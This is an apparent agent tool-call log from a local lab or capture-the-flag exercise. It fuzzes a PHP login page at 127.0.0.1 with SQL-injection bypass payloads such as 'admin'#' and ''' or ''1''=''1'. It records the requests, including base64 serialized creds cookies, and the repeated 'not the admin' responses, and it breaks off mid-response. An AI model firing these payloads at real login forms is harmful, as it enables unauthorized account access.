# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3MpGn5zj9Tot3gnpnbyRID5pEF3
- **Identifier**: sqli_variants_batch2

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 5
delay-seconds: 0
form:
    password: '{{params(p)}}'
    username: '{{params(u)}}'
fuzztag: true
https: auto
keyword: not the admin
max-body-size: 4096
max-requests: 20
method: POST
query: {}
redirect-times: 3
runtime_id: 2ce22a78-3dd2-4f30-8303-d95fd9042925
timeout: 10
url: http://127.0.0.1:32812/index.php
variables:
    p:
        - x
        - ''' or ''1''=''1'
        - ''') or (''1''=''1'
        - ''' or ''1''=''1'' -- '
    u:
        - admin
        - admin'#
        - admin' or '1'='1
        - ''' or 1=1#'
``````````

## Execution Result Preview

``````````
RESULT:
{
  "filtered_count": 0,
  "items": [
    {
      "artifact_error": null,
      "body_size": 3188,
      "duration_ms": 44,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 1,
      "keyword": "not the admin",
      "keyword_match_count": 1,
      "keyword_matches": [
        "  74 |         \u003cbutton type=\"submit\"\u003eLogin\u003c/button\u003e\n  75 |     \u003c/form\u003e\n  76 | \n  77 \u003e \u003ccenter\u003e\u003ch3\u003eUser: admin \u003cbr\u003eOh Sorry but...you are not the admin :( \u003c/h3\u003e\u003c/center\u003e\u003c/body\u003e\n                                                           ^~~~~~~~~~~~~~                       \n  78 | \u003c/html\u003e\n  79 | \n  80 | \n"
      ],
      "path": "/index.php",
      "preview_truncated": false,
      "redirect_count": 1,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /index.php HTTP/1.1\r\nHost: 127.0.0.1:32812\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nReferer: http://127.0.0.1:32812/index.php\r\nCookie: creds=YToyOntzOjg6InVzZXJuYW1lIjtzOjU6ImFkbWluIjtzOjg6InBhc3N3b3JkIjtzOjE6IngiO30%3D\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 316,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 12:04:22 GMT\r\nServer: Apache/2.4.25 (Debian)\r\nX-Powered-By: PHP/5.6.40\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 3188\r\n\r\n\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eAUTH 04\u003c/title\u003e\n    \u003cstyle\u003e\n        body {\n            background-color: #FFD90F; /* Bright yellow, reminiscent of The Simpsons */\n            background-image: url('./static/springfield_background.jpg'); /* An image of Springfield */\n            background-size: cover; /* Cover the entire background */\n            background-repeat: no-repeat; /* Do not repeat the background */\n            font-family: 'Arial', sans-serif; /* Clean, simple font */\n            text-align: center; /* Centering text */\n            height: 100vh; /* Full height of the viewport */\n            display: flex; /* Enables flexbox */\n            flex-direction: column; /* Stack children vertically */\n            justify-content: center; /* Center vertically */\n            align-items: center; /* Center horizontally */\n            margin: 0; /* Remove default margin */\n            padding: 0; /* Remove default padding */\n        }\n        h1, h2, h3 {\n            text-shadow: 2px 2px #000000; /* Black shadow for more readability */\n            color: #FFFFFF; /* White text color */\n        }\n        img {\n            max-width: 80%; /* Ensure image does not exceed the width of the screen */\n            height: auto; /* Maintain aspect ratio */\n        }\n        form {\n            margin-top: 20px; /* Add space above the form */\n            background-color: #FFFFFF; /* White background for the form */\n            padding: 20px; /* Padding inside the form */\n            border-radius: 10px; /* Rounded corners for the form */\n            display: inline-block; /* Center the form on the page */\n            box-shadow: 0 0 10px #000000; /* Subtle shadow around the form */\n        }\n        input[type=\"text\"], input[type=\"password\"] {\n            margin: 10px 0; /* Margin for top and bottom */\n            padding: 10px; /* Padding inside the input fields */\n            width: 200px; /* Set width for input fields */\n            border: 1px solid #ddd; /* Subtle border style */\n            border-radius: 5px; /* Rounded corners for the input fields */\n        }\n        button {\n            background-color: #6495ED; /* Cornflower blue background for the button */\n            color: #FFFFFF; /* White text color */\n            padding: 10px 20px; /* Padding inside the button */\n            border: none; /* No border for the button */\n            border-radius: 5px; /* Rounded corners for the button */\n            cursor: pointer; /* Pointer cursor on hover */\n            font-size: 16px; /* Larger text for the button */\n        }\n        button:hover {\n            background-color: #4169E1; /* Slightly darker blue on hover */\n        }\n    \u003c/style\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch1\u003eWelcome to Springfield!\u003c/h1\u003e\n    \u003cform action=\"index.php\" method=\"POST\"\u003e\n        Username: \u003cinput type=\"text\" name=\"username\"\u003e\u003cbr\u003e\n        Password: \u003cinput type=\"password\" name=\"password\"\u003e\u003cbr\u003e\n        \u003cbutton type=\"submit\"\u003eLogin\u003c/button\u003e\n    \u003c/form\u003e\n\n\u003ccenter\u003e\u003ch3\u003eUser: admin \u003cbr\u003eOh Sorry but...you are not the admin :( \u003c/h3\u003e\u003c/center\u003e\u003c/body\u003e\n\u003c/html\u003e\n\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3509310161.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 12:04:22 GMT\r\nServer: Apache/2.4.25 (Debian)\r\nX-Powered-By: PHP/5.6.40\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 3188\r\n\r\n\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eAUTH 04\u003c/title\u003e\n    \u003cstyle\u003e\n        body {\n            background-color: #FFD90F; /* Bright yellow, reminiscent of The Simpsons */\n            background-image: url('./static/springfield_background.jpg'); /* An image of Springfield */\n            background-size: cover; /* Cover the entire background */\n            background-repeat: no-repeat; /* Do not repeat the background */\n            font-family: 'Arial', sans-serif; /* Clean, simple font */\n            text-align: center; /* Centering text */\n            height: 100vh; /* Full height of the viewport */\n            display: flex; /* Enables flexbox */\n            flex-direction: column; /* Stack children vertically */\n            justify-content: center; /* Center vertically */\n            align-items: center; /* Center horizontally */\n            margin: 0; /* Remove default margin */\n            padding: 0; /* Remove default padding */\n        }\n        h1, h2, h3 {\n            text-shadow: 2px 2px #000000; /* Black shadow for more readability */\n            color: #FFFFFF; /* White text color */\n        }\n        img {\n            max-width: 80%; /* Ensure image does not exceed the width of the screen */\n            height: auto; /* Maintain aspect ratio */\n        }\n        form {\n            margin-top: 20px; /* Add space above the form */\n            background-color: #FFFFFF; /* White background for the form */\n            padding: 20px; /* Padding inside the form */\n            border-radius: 10px; /* Rounded corners for the form */\n            display: inline-block; /* Center the form on the page */\n            box-shadow: 0 0 10px #000000; /* Subtle shadow around the form */\n        }\n        input[type=\"text\"], input[type=\"password\"] {\n            margin: 10px 0; /* Margin for top and bottom */\n            padding: 10px; /* Padding inside the input fields */\n            width: 200px; /* Set width for input fields */\n            border: 1px solid #ddd; /* Subtle border style */\n            border-radius: 5px; /* Rounded corners for the input fields */\n        }\n        button {\n            background-color: #6495ED; /* Cornflower blue background for the button */\n            color: #FFFFFF; /* White text color */\n            padding: 10px 20px; /* Padding inside the button */\n            border: none; /* No border for the button */\n            border-radius: 5px; /* Rounded corners for the button */\n            cursor: pointer; /* Pointer cursor on hover */\n            font-size: 16px; /* Larger text for the button */\n        }\n        button:hover {\n            background-color: #4169E1; /* Slightly darker blue on hover */\n        }\n    \u003c/style\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch1\u003eWelcome to Springfield!\u003c/h1\u003e\n    \u003cform action=\"index.php\" method=\"POST\"\u003e\n        Username: \u003cinput type=\"text\" name=\"username\"\u003e\u003cbr\u003e\n        Password: \u003cinput type=\"password\" name=\"password\"\u003e\u003cbr\u003e\n        \u003cbutton type=\"submit\"\u003eLogin\u003c/button\u003e\n    \u003c/form\u003e\n\n\u003ccenter\u003e\u003ch3\u003eUser: admin \u003cbr\u003eOh Sorry but...you are not the admin :( \u003c/h3\u003e\u003c/center\u003e\u003c/body\u003e\n\u003c/html\u003e\n\n",
      "response_received": true,
      "response_size": 3387,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32812/index.php"
    },
    {
      "artifact_error": null,
      "body_size": 3188,
      "duration_ms": 48,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 2,
      "keyword": "not the admin",
      "keyword_match_count": 1,
      "keyword_matches": [
        "  74 |         \u003cbutton type=\"submit\"\u003eLogin\u003c/button\u003e\n  75 |     \u003c/form\u003e\n  76 | \n  77 \u003e \u003ccenter\u003e\u003ch3\u003eUser: admin \u003cbr\u003eOh Sorry but...you are not the admin :( \u003c/h3\u003e\u003c/center\u003e\u003c/body\u003e\n                                                           ^~~~~~~~~~~~~~                       \n  78 | \u003c/html\u003e\n  79 | \n  80 | \n"
      ],
      "path": "/index.php",
      "preview_truncated": false,
      "redirect_count": 1,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /index.php HTTP/1.1\r\nHost: 127.0.0.1:32812\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nReferer: http://127.0.0.1:32812/index.php\r\nCookie: creds=YToyOntzOjg6InVzZXJuYW1lIjtzOjU6ImFkbWluIjtzOjg6InBhc3N3b3JkIjtzOjExOiInIG9yICcxJz0nMSI7fQ%3D%3D\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 334,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 12:04:22 GMT\r\nServer: Apache/2.4.25 (Debian)\r\nX-Powered-By: PHP/5.6.40\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 3188\r\n\r\n\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eAUTH 04\u003c/title\u003e\n    \u003cstyle\u003e\n        body {\n            background-color: #FFD90F; /* Bright yellow, reminiscent of The Simpsons */\n            background-image: url('./static/springfield_background.jpg'); /* An image of Springfield */\n            background-size: cover; /* Cover the entire background */\n            background-repeat: no-repeat; /* Do not repeat the background */\n            font-family: 'Arial', sans-serif; /* Clean, simple font */\n            text-align: center; /* Centering text */\n            height: 100vh; /* Full height of the viewport */\n            display: flex; /* Enables flexbox */\n            flex-direction: column; /* Stack children vertically */\n            justify-content: center; /* Center vertically */\n            align-items: center; /* Center horizontally */\n            margin: 0; /* Remove default margin */\n            padding: 0; /* Remove default padding */\n        }\n        h1, h2, h3 {\n            text-shadow: 2px 2px #000000; /* Black shadow for more readability */\n            color: #FFFFFF; /* White text color */\n        }\n        img {\n            max-width: 80%; /* Ensure image does not exceed the width of the screen */\n            height: auto; /* Maintain aspect ratio */\n        }\n        form {\n            margin-top: 20px; /* Add space above the form */\n            background-color: #FFFFFF; /* White background for the form */\n            padding: 20px; /* Padding inside the form */\n            border-radius: 10px; /* Rounded corners for the form */\n            display: inline-block; /* Center the form on the page */\n            box-shadow: 0 0 10px #000000; /* Subtle shadow around the form */\n        }\n        input[type=\"text\"], input[type=\"password\"] {\n            margin: 10px 0; /* Margin for top and bottom */\n            padding: 10px; /* Padding inside the input fields */\n            width: 200px; /* Set width for input fields */\n            border: 1px solid #ddd; /* Subtle border style */\n            border-radius: 5px; /* Rounded corners for the input fields */\n        }\n        button {\n            background-color: #6495ED; /* Cornflower blue background for the button */\n            color: #FFFFFF; /* White text color */\n            padding: 10px 20px; /* Padding inside the button */\n            border: none; /* No border for the button */\n            border-radius: 5px; /* Rounded corners for the button */\n            cursor: pointer; /* Pointer cursor on hover */\n            font-size: 16px; /* Larger text for the button */\n        }\n        button:hover {\n            background-color: #4169E1; /* Slightly darker blue on hover */\n        }\n    \u003c/style\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch1\u003eWelcome to Springfield!\u003c/h1\u003e\n    \u003cform action=\"index.php\" method=\"POST\"\u003e\n        Username: \u003cinput type=\"text\" name=\"username\"\u003e\u003cbr\u003e\n        Password: \u003cinput type=\"password\" name=\"password\"\u003e\u003cbr\u003e\n        \u003cbutton type=\"submit\"\u003eLogin\u003c/button\u003e\n    \u003c/form\u003e\n\n\u003ccenter\u003e\u003ch3\u003eUser: admin \u003cbr\u003eOh Sorry but...you are not the admin :( \u003c/h3\u003e\u003c/center\u003e\u003c/body\u003e\n\u003c/html\u003e\n\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-814316808.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 12:04:22 GMT\r\nServer: Apache/2.4.25 (Debian)\r\nX-Powered-By: PHP/5.6.40\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 3188\r\n\r\n\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eAUTH 04\u003c/title\u003e\n    \u003cstyle\u003e\n        body {\n            background-color: #FFD90F; /* Bright yellow, reminiscent of The Simpsons */\n            background-image: url('./static/springfield_background.jpg'); /* An image of Springfield */\n            background-size: cover; /* Cover the entire background */\n            background-repeat: no-repeat; /* Do not repeat the background */\n            font-family: 'Arial', sans-serif; /* Clean, simple font */\n            text-align: center; /* Centering text */\n            height: 100vh; /* Full height of the viewport */\n            display: flex; /* Enables flexbox */\n            flex-direction: column; /* Stack children vertically */\n            justify-content: center; /* Center vertically */\n            align-items: center; /* Center horizontally */\n            margin: 0; /* Remove default margin */\n            padding: 0; /* Remove default padding */\n        }\n        h1, h2, h3 {\n            text-shadow: 2px 2px #000000; /* Black shadow for more readability */\n            color: #FFFFFF; /* White text color */\n        }\n        img {\n            max-width: 80%; /* Ensure image does not exceed the width of the screen */\n            height: auto; /* Maintain aspect ratio */\n        }\n        form {\n            margin-top: 20px; /* Add space above the form */\n            background-color: #FFFFFF; /* White background for the form */\n            padding: 20px; /* Padding inside the form */\n            border-radius: 10px; /* Rounded corners for the form */\n            display: inline-block; /* Center the form on the page */\n            box-shadow: 0 0 10px #000000; /* Subtle shadow around the form */\n        }\n        input[type=\"text\"], input[type=\"password\"] {\n            margin: 10px 0; /* Margin for top and bottom */\n            padding: 10px; /* Padding inside the input fields */\n            width: 200px; /* Set width for input fields */\n            border: 1px solid #ddd; /* Subtle border style */\n            border-radius: 5px; /* Rounded corners for the input fields */\n        }\n        button {\n            background-color: #6495ED; /* Cornflower blue background for the button */\n            color: #FFFFFF; /* White text color */\n            padding: 10px 20px; /* Padding inside the button */\n            border: none; /* No border for the button */\n            border-radius: 5px; /* Rounded corners for the button */\n            cursor: pointer; /* Pointer cursor on hover */\n            font-size: 16px; /* Larger text for the button */\n        }\n        button:hover {\n            background-color: #4169E1; /* Slightly darker blue on hover */\n        }\n    \u003c/style\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch1\u003eWelcome to Springfield!\u003c/h1\u003e\n    \u003cform action=\"index.php\" method=\"POST\"\u003e\n        Username: \u003cinput type=\"text\" name=\"username\"\u003e\u003cbr\u003e\n        Password: \u003cinput type=\"password\" name=\"password\"\u003e\u003cbr\u003e\n        \u003cbutton type=\"submit\"\u003eLogin\u003c/button\u003e\n    \u003c/form\u003e\n\n\u003ccenter\u003e\u003ch3\u003eUser: admin \u003cbr\u003eOh Sorry but...you are not the admin :( \u003c/h3\u003e\u003c/center\u003e\u003c/body\u003e\n\u003c/html\u003e\n\n",
      "response_received": true,
      "response_size": 3387,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32812/index.php"
    },
    {
      "artifact_error": null,
      "body_size": 3188,
      "duration_ms": 40,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 3,
      "keyword": "not the admin",
      "keyword_match_count": 1,
      "keyword_matches": [
        "  74 |         \u003cbutton type=\"submit\"\u003eLogin\u003c/button\u003e\n  75 |     \u003c/form\u003e\n  76 | \n  77 \u003e \u003ccenter\u003e\u003ch3\u003eUser: admin \u003cbr\u003eOh Sorry but...you are not the admin :( \u003c/h3\u003e\u003c/center\u003e\u003c/body\u003e\n                                                           ^~~~~~~~~~~~~~                       \n  78 | \u003c/html\u003e\n  79 | \n  80 | \n"
      ],
      "path": "/index.php",
      "preview_truncated": false,
      "redirect_count": 1,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /index.php HTTP/1.1\r\nHost: 127.0.0.1:32812\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nReferer: http://127.0.0.1:32812/index.php\r\nCookie: creds=YToyOntzOjg6InVzZXJuYW1lIjtzOjU6ImFkbWluIjtzOjg6InBhc3N3b3JkIjtzOjEzOiInKSBvciAoJzEnPScxIjt9\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 330,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 12:04:22 GMT\r\nServer: Apache/2.4.25 (Debian)\r\nX-Powered-By: PHP/5.6.40\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 3188\r\n\r\n\n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eAUTH 04\u003c/title\u003e\n    \u003cstyle\u003e\n        body {\n            background-color: #FFD90F; /* Bright yellow, reminiscent of The Simpsons */\n            background-image: url('./static/springfield_background.jpg'); /* An image of Springfield */\n            background-size: cover; /* Cover the entire background */\n            background-repeat: no-repeat; /* Do not repeat the background */\n            font-family: 'Arial', sans-serif; /* Clean, simple font */\n            text-align: center; /* Centering text */\n            height: 100vh; /* Full height of the viewport */\n            display: flex; /* Enables flexbox */\n            flex-direction: column; /* Stack children vertically */\n            justify-content: center; /* Center vertically */\n            align-items: center; /* Center horizontally */\n            margin: 0; /* Remove default margin */\n            padding: 0; /* Remove default padding */\n        }\n        h1, h2, h3 {\n            text-shadow: 2px 2px #000000; /* Black shadow for more readability */\n            color: #FFFFFF; /* White text color */\n        }\n        img {\n            max-width: 80%; /* Ensure image does not exceed the width of the screen */\n            height: auto; /* Maintain aspect ratio */\n        }\n        form {\n            margin-top: 20px; /* Add space above the form */\n            background-color: #FFFFFF; /* White background for the form */\n            padding: 20px; /* Padding inside the form */\n            border-radius: 10px; /* Rounded corners for the form */\n            display: inline-block; /* Center the form on the page */\n            box-shadow: 0 0 10px #000000; /* Subtle shadow around the form */\n        }\n        input[type=\"text\"], input[type=\"password\"] {\n            margin: 10px 0; /* Margin for top and bottom */\n            padding: 10px; /* Padding inside the input fields */\n            width: 200px; /* Set width for input fields */\n            border: 1px solid #ddd; /* Subtle border style */\n            border-radius: 5px; /* Rounded corners for the input fields */\n        }\n        button {\n            background-color: #6495ED; /* Cornflower blue background for the button */\n            color: #FFFFFF; /* White text color */\n            padding: 10

... [truncated 50755 tokens, 203199 bytes and 1860 lines from the middle; inspect artifacts (see ARTIFACT: paths)] ...

2, h3 {
            text-shadow: 2px 2px #000000; /* Black shadow for more readability */
            color: #FFFFFF; /* White text color */
        }
        img {
            max-width: 80%; /* Ensure image does not exceed the width of the screen */
            height: auto; /* Maintain aspect ratio */
        }
        form {
            margin-top: 20px; /* Add space above the form */
            background-color: #FFFFFF; /* White background for the form */
            padding: 20px; /* Padding inside the form */
            border-radius: 10px; /* Rounded corners for the form */
            display: inline-block; /* Center the form on the page */
            box-shadow: 0 0 10px #000000; /* Subtle shadow around the form */
        }
        input[type="text"], input[type="password"] {
            margin: 10px 0; /* Margin for top and bottom */
            padding: 10px; /* Padding inside the input fields */
            width: 200px; /* Set width for input fields */
            border: 1px solid #ddd; /* Subtle border style */
            border-radius: 5px; /* Rounded corners for the input fields */
        }
        button {
            background-color: #6495ED; /* Cornflower blue background for the button */
            color: #FFFFFF; /* White text color */
            padding: 10px 20px; /* Padding inside the button */
            border: none; /* No border for the button */
            border-radius: 5px; /* Rounded corners for the button */
            cursor: pointer; /* Pointer cursor on hover */
            font-size: 16px; /* Larger text for the button */
        }
        button:hover {
            background-color: #4169E1; /* Slightly darker blue on hover */
        }
    </style>
</head>
<body>
    <h1>Welcome to Springfield!</h1>
    <form action="index.php" method="POST">
        Username: <input type="text" name="username"><br>
        Password: <input type="password" name="password"><br>
        <button type="submit">Login</button>
    </form>

<center><h3>User: admin'# <br>Oh Sorry but...you are not the admin :( </h3></center></body>
</html>


Keyword Match [not the admin]:
  74 |         <button type="submit">Login</button>
  75 |     </form>
  76 | 
  77 > <center><h3>User: admin'# <br>Oh Sorry but...you are not the admin :( </h3></center></body>
                                                             ^~~~~~~~~~~~~~                       
  78 | </html>
  79 | 
  80 | 


--- Request #7 ---
URL: http://127.0.0.1:32812/index.php
Path: /index.php
HTTPS: false
Status: 200
Size: 3190 bytes
Duration: 30ms
request #7 packet (preview):
GET /index.php HTTP/1.1
Host: 127.0.0.1:32812
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Referer: http://127.0.0.1:32812/index.php
Cookie: creds=YToyOntzOjg6InVzZXJuYW1lIjtzOjc6ImFkbWluJyMiO3M6ODoicGFzc3dvcmQiO3M6MTM6IicpIG9yICgnMSc9JzEiO30%3D


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-36859202.txt
Response:
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 12:04:22 GMT
Server: Apache/2.4.25 (Debian)
X-Powered-By: PHP/5.6.40
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 3190


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>AUTH 04</title>
    <style>
        body {
            background-color: #FFD90F; /* Bright yellow, reminiscent of The Simpsons */
            background-image: url('./static/springfield_background.jpg'); /* An image of Springfield */
            background-size: cover; /* Cover the entire background */
            background-repeat: no-repeat; /* Do not repeat the background */
            font-family: 'Arial', sans-serif; /* Clean, simple font */
            text-align: center; /* Centering text */
            height: 100vh; /* Full height of the viewport */
            display: flex; /* Enables flexbox */
            flex-direction: column; /* Stack children vertically */
            justify-content: center; /* Center vertically */
            align-items: center; /* Center horizontally */
            margin: 0; /* Remove default margin */
            padding: 0; /* Remove default padding */
        }
        h1, h2, h3 {
            text-shadow: 2px 2px #000000; /* Black shadow for more readability */
            color: #FFFFFF; /* White text color */
        }
        img {
            max-width: 80%; /* Ensure image does not exceed the width of the screen */
            height: auto; /* Maintain aspect ratio */
        }
        form {
            margin-top: 20px; /* Add space above the form */
            background-color: #FFFFFF; /* White background for the form */
            padding: 20px; /* Padding inside the form */
            border-radius: 10px; /* Rounded corners for the form */
            display: inline-block; /* Center the form on the page */
            box-shadow: 0 0 10px #000000; /* Subtle shadow around the form */
        }
        input[type="text"], input[type="password"] {
            margin: 10px 0; /* Margin for top and bottom */
            padding: 10px; /* Padding inside the input fields */
            width: 200px; /* Set width for input fields */
            border: 1px solid #ddd; /* Subtle border style */
            border-radius: 5px; /* Rounded corners for the input fields */
        }
        button {
            background-color: #6495ED; /* Cornflower blue background for the button */
            color: #FFFFFF; /* White text color */
            padding: 10px 20px; /* Padding inside the button */
            border: none; /* No border for the button */
            border-radius: 5px; /* Rounded corners for the button */
            cursor: pointer; /* Pointer cursor on hover */
            font-size: 16px; /* Larger text for the button */
        }
        button:hover {
            background-color: #4169E1; /* Slightly darker blue on hover */
        }
    </style>
</head>
<body>
    <h1>Welcome to Springfield!</h1>
    <form action="index.php" method="POST">
        Username: <input type="text" name="username"><br>
        Password: <input type="password" name="password"><br>
        <button type="submit">Login</button>
    </form>

<center><h3>User: admin'# <br>Oh Sorry but...you are not the admin :( </h3></center></body>
</html>


Keyword Match [not the admin]:
  74 |         <button type="submit">Login</button>
  75 |     </form>
  76 | 
  77 > <center><h3>User: admin'# <br>Oh Sorry but...you are not the admin :( </h3></center></body>
                                                             ^~~~~~~~~~~~~~                       
  78 | </html>
  79 | 
  80 | 


--- Request #8 ---
URL: http://127.0.0.1:32812/index.php
Path: /index.php
HTTPS: false
Status: 200
Size: 3190 bytes
Duration: 37ms
request #8 packet (preview):
GET /index.php HTTP/1.1
Host: 127.0.0.1:32812
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Referer: http://127.0.0.1:32812/index.php
Cookie: creds=YToyOntzOjg6InVzZXJuYW1lIjtzOjc6ImFkbWluJyMiO3M6ODoicGFzc3dvcmQiO3M6MTY6Iicgb3IgJzEnPScxJyAtLSAiO30%3D


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-253416621.txt
Response:
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 12:04:22 GMT
Server: Apache/2.4.25 (Debian)
X-Powered-By: PHP/5.6.40
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 3190


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>AUTH 04</title>
    <style>
        body {
            background-color: #FFD90F; /* Bright yellow, reminiscent of The Simpsons */
            background-image: url('./static/springfield_background.jpg'); /* An image of Springfield */
            background-size: cover; /* Cover the entire background */
            background-repeat: no-repeat; /* Do not repeat the background */
            font-family: 'Arial', sans-serif; /* Clean, simple font */
            text-align: center; /* Centering text */
            height: 100vh; /* Full height of the viewport */
            display: flex; /* Enables flexbox */
            flex-direction: column; /* Stack children vertically */
            justify-content: center; /* Center vertically */
            align-items: center; /* Center horizontally */
            margin: 0; /* Remove default margin */
            padding: 0; /* Remove default padding */
        }
        h1, h2, h3 {
            text-shadow: 2px 2px #000000; /* Black shadow for more readability */
            color: #FFFFFF; /* White text color */
        }
        img {
            max-width: 80%; /* Ensure image does not exceed the width of the screen */
            height: auto; /* Maintain aspect ratio */
        }
        form {
            margin-top: 20px; /* Add space above the form */
            background-color: #FFFFFF; /* White background for the form */
            padding: 20px; /* Padding inside the form */
            border-radius: 10px; /* Rounded corners for the form */
            display: inline-block; /* Center the form on the page */
            box-shadow: 0 0 10px #000000; /* Subtle shadow around the form */
        }
        input[type="text"], input[type="password"] {
            margin: 10px 0; /* Margin for top and bottom */
            padding: 10px; /* Padding inside the input fields */
            width: 200px; /* Set width for input fields */
            border: 1px solid #ddd; /* Subtle border style */
            border-radius: 5px; /* Rounded corners for the input fields */
        }
        button {
            background-color: #6495ED; /* Cornflower blue background for the button */
            color: #FFFFFF; /* White text color */
            padding: 10px 20px; /* Padding inside the button */
            border: none; /* No border for the button */
            border-radius: 5px; /* Rounded corners for the button */
            cursor: pointer; /* Pointer cursor on hover */
            font-size: 16px; /* Larger text for the button */
        }
        button:hover {
            background-color: #4169E1; /* Slightly darker blue on hover */
        }
    </style>
</head>
<body>
    <h1>Welcome to Springfield!</h1>
    <form action="index.php" method="POST">
        Username: <input type="text" name="username"><br>
        Password: <input type="password" name="password"><br>
        <button type="submit">Login</button>
    </form>

<center><h3>User: admin'# <br>Oh Sorry but...you are not the admin :( </h3></center></body>
</html>


Keyword Match [not the admin]:
  74 |         <button type="submit">Login</button>
  75 |     </form>
  76 | 
  77 > <center><h3>User: admin'# <br>Oh Sorry but...you are not the admin :( </h3></center></body>
                                                             ^~~~~~~~~~~~~~                       
  78 | </html>
  79 | 
  80 | 


--- Request #9 ---
URL: http://127.0.0.1:32812/index.php
Path: /index.php
HTTPS: false
Status: 200
Size: 3199 bytes
Duration: 43ms
request #9 packet (preview):
GET /index.php HTTP/1.1
Host: 127.0.0.1:32812
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Referer: http://127.0.0.1:32812/index.php
Cookie: creds=YToyOntzOjg6InVzZXJuYW1lIjtzOjE2OiJhZG1pbicgb3IgJzEnPScxIjtzOjg6InBhc3N3b3JkIjtzOjE6IngiO30%3D


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-4251477038.txt
Response:
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 12:04:22 GMT
Server: Apache/2.4.25 (Debian)
X-Powered-By: PHP/5.6.40
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 3199


<!DOCTYPE html>
